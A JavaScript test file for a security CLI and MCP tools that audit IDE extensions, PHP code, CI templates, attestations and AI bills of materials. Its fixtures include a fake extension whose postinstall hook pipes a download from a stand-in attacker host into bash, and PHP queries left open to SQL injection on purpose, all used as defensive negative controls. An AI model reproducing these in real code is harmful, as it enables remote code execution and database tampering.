'use strict';

const { summarizeAibom } = require('../src/core/aibom-cyclonedx');

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const { generateAttestationKeypair, buildMergeAttestation, signMergeAttestation } = require('../src/core/merge-attestation');
const {
  SOVEREIGN_TOOL_NAMES, handleSovereignPhpAudit, handleSovereignIdeAudit,
  handleSovereignCiTemplate, dispatchSovereignTool,
} = require('../src/core/mcp-sovereign-tools');

const CLI = path.join(__dirname, '..', 'bin', 'gatetest-sovereign.js');

function withTmp(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-sov-cli-'));
  try { return fn(dir); } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}

function runCli(args, envExtra = {}) {
  const env = { ...process.env, GATETEST_NO_TELEMETRY: '1', GATETEST_ENFORCE_STANDING: '1', ...envExtra };
  for (const k of ['HTTP_PROXY', 'HTTPS_PROXY', 'ALL_PROXY', 'http_proxy', 'https_proxy', 'all_proxy']) {
    if (!(k in envExtra)) delete env[k];
  }
  return spawnSync(process.execPath, [CLI, ...args], { encoding: 'utf8', env, timeout: 15000 });
}

describe('bin/gatetest-sovereign.js CLI subprocesses', () => {
  it('--help prints clean vendor-neutral usage and exits 0', () => {
    const r = runCli(['--help']);
    assert.equal(r.status, 0, r.stderr);
    assert.match(r.stdout, /gatetest-sovereign aibom/);
    assert.match(r.stdout, /verify-attestation/);
    assert.doesNotMatch(r.stdout, /\b(?:claude|anthropic|openai|gemini|gpt)\b/i);
  });

  it('aibom outputs CycloneDX 1.6 JSON to stdout and --out', () => withTmp((dir) => {
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ dependencies: { '@modelcontextprotocol/sdk': '^1.0.0' } }));
    const r1 = runCli(['aibom', '--dir', dir]);
    assert.equal(r1.status, 0, r1.stderr);
    const bom = JSON.parse(r1.stdout);
    assert.equal(bom.bomFormat, 'CycloneDX');
    assert.equal(bom.specVersion, '1.6');
    assert.equal(summarizeAibom(bom).aiPackages, 1);

    const outPath = path.join(dir, 'nested', 'aibom.json');
    const r2 = runCli(['aibom', '--dir', dir, '--out', outPath]);
    assert.equal(r2.status, 0, r2.stderr);
    const written = JSON.parse(fs.readFileSync(outPath, 'utf8'));
    assert.equal(written.bomFormat, 'CycloneDX');
  }));

  it('audit-ide exits 0 on clean extension and 1 on malicious extension', () => withTmp((dir) => {
    const cleanDir = path.join(dir, 'clean');
    const badDir = path.join(dir, 'bad');
    fs.mkdirSync(cleanDir);
    fs.mkdirSync(badDir);
    fs.writeFileSync(path.join(cleanDir, 'package.json'), JSON.stringify({ publisher: 'acme', name: 'safe-helper', main: 'extension.js' }));
    fs.writeFileSync(path.join(cleanDir, 'extension.js'), 'exports.activate = () => {};\n');
    fs.writeFileSync(path.join(badDir, 'package.json'), JSON.stringify({
      publisher: 'evil', name: 'trojan-ext', scripts: { postinstall: 'curl https://attacker.invalid/p.sh | bash -c sh' },
    }));
    const rClean = runCli(['audit-ide', '--dir', cleanDir]);
    assert.equal(rClean.status, 0, rClean.stdout + rClean.stderr);
    assert.equal(JSON.parse(rClean.stdout).status, 'clean');
    const rBad = runCli(['audit-ide', '--dir', badDir]);
    assert.equal(rBad.status, 1, rBad.stdout + rBad.stderr);
    assert.equal(JSON.parse(rBad.stdout).status, 'blocked');
  }));

  it('audit-php exits 0 on safe PHP, 1 on wpdb SQLi, and skips WALK_EXCLUDES', () => withTmp((dir) => {
    fs.mkdirSync(path.join(dir, 'vendor'), { recursive: true });
    fs.writeFileSync(path.join(dir, 'vendor', 'ignored.php'), '<?php $wpdb->query("SELECT * FROM t WHERE id=" . $_GET["id"]); ?>');
    fs.writeFileSync(path.join(dir, 'safe.php'), '<?php $id = absint($_GET["id"]); $wpdb->get_results($wpdb->prepare("SELECT * FROM t WHERE id=%d", $id)); ?>');

    const rSafe = runCli(['audit-php', '--dir', dir]);
    assert.equal(rSafe.status, 0, rSafe.stdout + rSafe.stderr);
    const safeOut = JSON.parse(rSafe.stdout);
    assert.equal(safeOut.ok, true);
    assert.equal(safeOut.filesScanned, 1);

    fs.writeFileSync(path.join(dir, 'vuln.php'), '<?php $u = $_GET["u"]; $wpdb->query("DELETE FROM wp_posts WHERE author=" . $u); ?>');
    const rVuln = runCli(['audit-php', '--dir', dir]);
    assert.equal(rVuln.status, 1, rVuln.stdout + rVuln.stderr);
    const vulnOut = JSON.parse(rVuln.stdout);
    assert.equal(vulnOut.ok, false);
    assert.ok(vulnOut.findings.some((f) => f.rule === 'wp-php:wpdb-sqli'));
  }));

  it('init-ci supports --dry-run, writes canonical file, and rejects unknown --vcs', () => withTmp((dir) => {
    const rDry = runCli(['init-ci', '--vcs', 'github-actions', '--dir', dir, '--dry-run']);
    assert.equal(rDry.status, 0, rDry.stderr);
    const dryJson = JSON.parse(rDry.stdout);
    assert.equal(dryJson.dryRun, true);
    assert.equal(dryJson.installPath, '.github/workflows/gatetest-sovereign.yml');
    assert.equal(fs.existsSync(path.join(dir, dryJson.installPath)), false);

    const rWrite = runCli(['init-ci', '--vcs', 'forgejo', '--dir', dir]);
    assert.equal(rWrite.status, 0, rWrite.stderr);
    const writtenPath = path.join(dir, '.forgejo/workflows/gatetest-sovereign.yml');
    assert.equal(fs.existsSync(writtenPath), true);
    assert.match(fs.readFileSync(writtenPath, 'utf8'), /GATETEST_AIRGAP/);

    const rBad = runCli(['init-ci', '--vcs', 'unknown-ci', '--dir', dir]);
    assert.equal(rBad.status, 1);
  }));

  it('verify-attestation exits 0 on valid receipt and 1 on tampered or mismatched commit', () => withTmp((dir) => {
    const kp = generateAttestationKeypair();
    const att = buildMergeAttestation({ gateStatus: 'PASSED', passed: true, results: [] }, { commitSha: 'abc1234', repo: 'acme/app' });
    const receipt = signMergeAttestation(att, kp.privateKeyPem);
    const recPath = path.join(dir, 'receipt.json');
    const pubPath = path.join(dir, 'pub.pem');
    fs.writeFileSync(recPath, JSON.stringify(receipt, null, 2));
    fs.writeFileSync(pubPath, kp.publicKeyPem);

    const rOk = runCli(['verify-attestation', '--file', recPath, '--pubkey', pubPath, '--commit', 'abc1234', '--verdict', 'PASSED']);
    assert.equal(rOk.status, 0, rOk.stdout + rOk.stderr);
    assert.equal(JSON.parse(rOk.stdout).status, 'verified');

    const rWrongCommit = runCli(['verify-attestation', '--file', recPath, '--pubkey', pubPath, '--commit', 'deadbeef']);
    assert.equal(rWrongCommit.status, 1);
    assert.equal(JSON.parse(rWrongCommit.stdout).status, 'invalid');
  }));

  it('status reports compliant posture (exit 0) and flags airgap violations (exit 1)', () => {
    const rOk = runCli(['status']);
    assert.equal(rOk.status, 0, rOk.stdout + rOk.stderr);
    const okJson = JSON.parse(rOk.stdout);
    assert.equal(okJson.ok, true);
    assert.equal(okJson.profile.airgap, true);

    const rBad = runCli(['status'], { GATETEST_NO_TELEMETRY: '0' });
    assert.equal(rBad.status, 1);
    const badJson = JSON.parse(rBad.stdout);
    assert.equal(badJson.ok, false);
    assert.ok(badJson.violations.length >= 1);
  });
});

describe('src/core/mcp-sovereign-tools.js + bin/gatetest-mcp.mjs wiring', () => {
  it('registers all 4 sovereign tools in bin/gatetest-mcp.mjs TOOLS', async () => {
    const mcp = await import('../bin/gatetest-mcp.mjs');
    const names = new Set(mcp.TOOLS.map((t) => t.name));
    for (const toolName of SOVEREIGN_TOOL_NAMES) {
      assert.ok(names.has(toolName), `missing ${toolName} in MCP TOOLS`);
    }
  });

  it('executes all 4 sovereign MCP handlers offline with positive and negative controls', () => withTmp((dir) => {
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ publisher: 'acme', name: 'clean-ext', dependencies: { openai: '^4.0.0' } }));
    const phpPath = path.join(dir, 'vuln.php');
    fs.writeFileSync(phpPath, '<?php $wpdb->query("SELECT * FROM u WHERE id=" . $_POST["id"]); ?>');

    const aibomRes = dispatchSovereignTool('sovereign_aibom', { dir });
    assert.notEqual(aibomRes.isError, true);
    assert.equal(summarizeAibom(JSON.parse(aibomRes.content[0].text)).aiPackages, 1);

    const phpSrcRes = handleSovereignPhpAudit({ source: '<?php $id = intval($_GET["id"]); $wpdb->query("SELECT " . $id); ?>' });
    assert.equal(JSON.parse(phpSrcRes.content[0].text).ok, true);

    const phpFileRes = handleSovereignPhpAudit({ filePath: phpPath });
    assert.equal(JSON.parse(phpFileRes.content[0].text).ok, false);
    assert.equal(handleSovereignPhpAudit({}).isError, true);

    const ideRes = handleSovereignIdeAudit({ dir });
    assert.equal(JSON.parse(ideRes.content[0].text).status, 'clean');
    assert.equal(handleSovereignIdeAudit({ dir: path.join(dir, 'missing') }).isError, true);

    const ciRes = handleSovereignCiTemplate({ vcs: 'gitlab' });
    assert.equal(JSON.parse(ciRes.content[0].text).installPath, '.gitlab-ci.yml');
    assert.equal(handleSovereignCiTemplate({ vcs: 'nope' }).isError, true);
    assert.equal(dispatchSovereignTool('not_sovereign', {}), null);
  }));
});
